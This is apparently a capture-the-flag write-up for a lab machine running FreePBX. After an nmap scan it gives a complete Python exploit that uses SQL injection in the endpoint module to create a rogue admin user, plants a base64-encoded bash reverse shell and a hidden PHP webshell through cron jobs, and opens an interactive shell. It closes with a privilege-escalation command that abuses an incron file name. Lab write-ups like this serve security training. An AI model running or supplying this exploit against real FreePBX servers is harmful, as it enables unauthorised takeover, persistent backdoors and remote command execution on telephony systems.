```Shell
 nmap -sSVC -A 10.129.4.92      
Starting Nmap 7.95 ( https://nmap.org ) at 2026-06-07 02:12 +07
Nmap scan report for 10.129.4.92
Host is up (0.38s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: 400 Bad Request
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running (JUST GUESSING): Linux 4.X|5.X|2.6.X|3.X (97%), MikroTik RouterOS 7.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:6.0
Aggressive OS guesses: Linux 4.15 - 5.19 (97%), Linux 5.0 - 5.14 (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 3.4 - 3.10 (91%), Linux 4.15 (91%), Linux 2.6.32 - 3.10 (90%), Linux 4.19 - 5.15 (90%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops

TRACEROUTE (using port 443/tcp)
HOP RTT       ADDRESS
1   384.89 ms 10.10.14.1
2   385.08 ms 10.129.4.92

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 63.72 seconds
```

Exploit.py
```Python
#!/usr/bin/env python3
import requests
import urllib3
import sys
import time
import hashlib
import random
import string
import base64

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def info(msg): print(f"[*] {msg}")
def good(msg): print(f"[+] {msg}")
def warn(msg): print(f"[!] {msg}")
def fail(msg): print(f"[-] {msg}")

def check_target(session, base_url):
    url = f"{base_url}/admin/ajax.php"
    params = {
        "module": r"FreePBX\modules\endpoint\ajax",
        "command": "model",
        "template": "x",
        "model": "model",
        "brand": "x"
    }
    try:
        r = session.get(url, params=params, verify=False, timeout=15)
        if r.status_code in [200, 500]:
            good(f"Endpoint reachable — HTTP {r.status_code}")
            return True
        fail(f"Unexpected status: {r.status_code}")
    except Exception as e:
        fail(f"Connection error: {e}")
    return False

def inject(session, base_url, sql):
    url = f"{base_url}/admin/ajax.php"
    payload = f"x';{sql}-- -"
    params = {
        "module": r"FreePBX\modules\endpoint\ajax",
        "command": "model",
        "template": "x",
        "model": "model",
        "brand": payload
    }
    try:
        r = session.get(url, params=params, verify=False, timeout=20)
        return r.status_code in [200, 500]
    except Exception as e:
        warn(f"Injection request timed out/error, but SQL may still have run: {e}")
        return True

def create_admin(session, base_url):
    suffix = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
    username = f"pwned_{suffix}"
    password = "Pwned@HTB2025!"
    pw_hash = hashlib.sha1(password.encode()).hexdigest()

    sql = (
        "INSERT INTO ampusers (username,password_sha1,sections) "
        f"VALUES ('{username}','{pw_hash}','*') "
        f"ON DUPLICATE KEY UPDATE password_sha1='{pw_hash}',sections='*'"
    )

    if inject(session, base_url, sql):
        good(f"Admin user created/attempted → {username} / {password}")
        good(f"Try login: {base_url}/admin/config.php")
        return username, password

    fail("Admin injection failed")
    return None, None

def verify_admin_login(session, base_url, username, password):
    info(f"Verifying admin login for {username}...")
    login_url = f"{base_url}/admin/config.php"
    data = {
        "username": username,
        "password": password,
        "display": ""
    }

    try:
        r = session.post(
            login_url,
            data=data,
            verify=False,
            timeout=25,
            allow_redirects=True
        )

        text = r.text.lower()
        if "logout" in text or "freepbx administration" in text:
            good("Admin login successful")
            return True

        warn("Login check inconclusive. Try manually in browser.")
        return False

    except requests.exceptions.ReadTimeout:
        warn("Login verify timed out. Skipping, exploit continues.")
        return False
    except Exception as e:
        warn(f"Login verify skipped: {e}")
        return False

def drop_reverse_shell(session, base_url, lhost, lport):
    info(f"Injecting reverse shell cron → {lhost}:{lport}")

    cmd = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    cmd_b64 = base64.b64encode(cmd.encode()).decode()
    command = f"echo {cmd_b64}|base64 -d|bash"

    sql = (
        "INSERT INTO cron_jobs "
        "(modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) "
        f"VALUES ('sysadmin','revshell','{command}',NULL,'* * * * *',30,1,1) "
        "ON DUPLICATE KEY UPDATE command=VALUES(command),enabled=1"
    )

    if inject(session, base_url, sql):
        good("Reverse shell cron entry inserted/attempted")
        good(f"Listener: nc -lvnp {lport}")
        return True

    fail("Reverse shell injection failed")
    return False

def drop_webshell(session, base_url):
    info("Dropping fallback webshell via cron_jobs...")

    shell_b64 = "PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg=="
    shell_path = "/var/www/html/admin/assets/.s.php"
    command = f"echo {shell_b64}|base64 -d>{shell_path}"

    sql = (
        "INSERT INTO cron_jobs "
        "(modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order) "
        f"VALUES ('sysadmin','webshell','{command}',NULL,'* * * * *',30,1,1) "
        "ON DUPLICATE KEY UPDATE command=VALUES(command),enabled=1"
    )

    if inject(session, base_url, sql):
        good("Webshell cron entry inserted/attempted")
        return f"{base_url}/admin/assets/.s.php"

    fail("Webshell injection failed")
    return None

def wait_for_webshell(session, shell_url, timeout=80):
    if not shell_url:
        return None

    info(f"Waiting for webshell: {shell_url}")

    start = time.time()
    while time.time() - start < timeout:
        try:
            r = session.get(shell_url, params={"c": "id"}, verify=False, timeout=8)
            if r.status_code == 200 and "uid=" in r.text:
                good(f"Webshell live: {shell_url}")
                good(r.text.strip())
                return shell_url
        except Exception:
            pass

        print(".", end="", flush=True)
        time.sleep(5)

    print()
    warn("Webshell not confirmed")
    return None

def interactive_shell(session, shell_url):
    good("Pseudo-shell started. Type exit to quit.")

    while True:
        try:
            cmd = input("webshell> ").strip()
            if cmd.lower() in ["exit", "quit"]:
                break
            if not cmd:
                continue

            r = session.get(shell_url, params={"c": cmd}, verify=False, timeout=15)
            print(r.text.strip())

        except KeyboardInterrupt:
            print()
            break
        except Exception as e:
            warn(f"Command error: {e}")

def cleanup(session, base_url):
    info("Cleaning cron_jobs entries...")
    sql = "DELETE FROM cron_jobs WHERE jobname IN ('revshell','webshell')"
    inject(session, base_url, sql)
    good("Cleanup attempted")

def main():
    if len(sys.argv) != 4:
        print(f"Usage: python3 {sys.argv[0]} <URL> <LHOST> <LPORT>")
        print(f"Example: python3 {sys.argv[0]} http://connected.htb 10.10.15.190 4444")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")
    lhost = sys.argv[2]
    lport = sys.argv[3]

    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0",
        "Referer": f"{base_url}/admin/config.php"
    })

    info(f"Target: {base_url}")
    info(f"LHOST : {lhost}")
    info(f"LPORT : {lport}")

    if not check_target(session, base_url):
        sys.exit(1)

    username, password = create_admin(session, base_url)

    if username:
        verify_admin_login(session, base_url, username, password)

    print()
    warn(f"Start listener now: nc -lvnp {lport}")
    input("Press ENTER when listener is ready... ")

    drop_reverse_shell(session, base_url, lhost, lport)

    info("Waiting around 70 seconds for cron reverse shell...")
    for i in range(70, 0, -1):
        print(f"\rShell may arrive in ~{i}s ", end="", flush=True)
        time.sleep(1)
    print()

    shell_url = drop_webshell(session, base_url)
    live_shell = wait_for_webshell(session, shell_url)

    if live_shell:
        interactive_shell(session, live_shell)
        cleanup(session, base_url)
    else:
        warn("No webshell confirmed. Check your netcat tab.")
        warn(f"Manual check: curl -k '{base_url}/admin/assets/.s.php?c=id'")

if __name__ == "__main__":
    main()
```

```Shell
python3 exploit.py http://connected.htb 10.10.15.190 4444
```
Get shell

The user flag was available at this stage, but its value is intentionally omitted from this public write-up.

# Privilege Escalation
```Shell
printf x > "/var/spool/asterisk/incron/api.fwconsole-commands.eJyLVspIzSmwVtBPyszTTy5Q0C_Kzy8BE3olFSUK+mWJRfrl5eX6GSW5OXBhmPKM3PwUBTMTExzKlHQUlEoq8pRiAfgXIsY="
```

```Shell
cat /var/www/html/root.txt
```

The root flag was available at this stage, but its value is intentionally omitted from this public write-up.



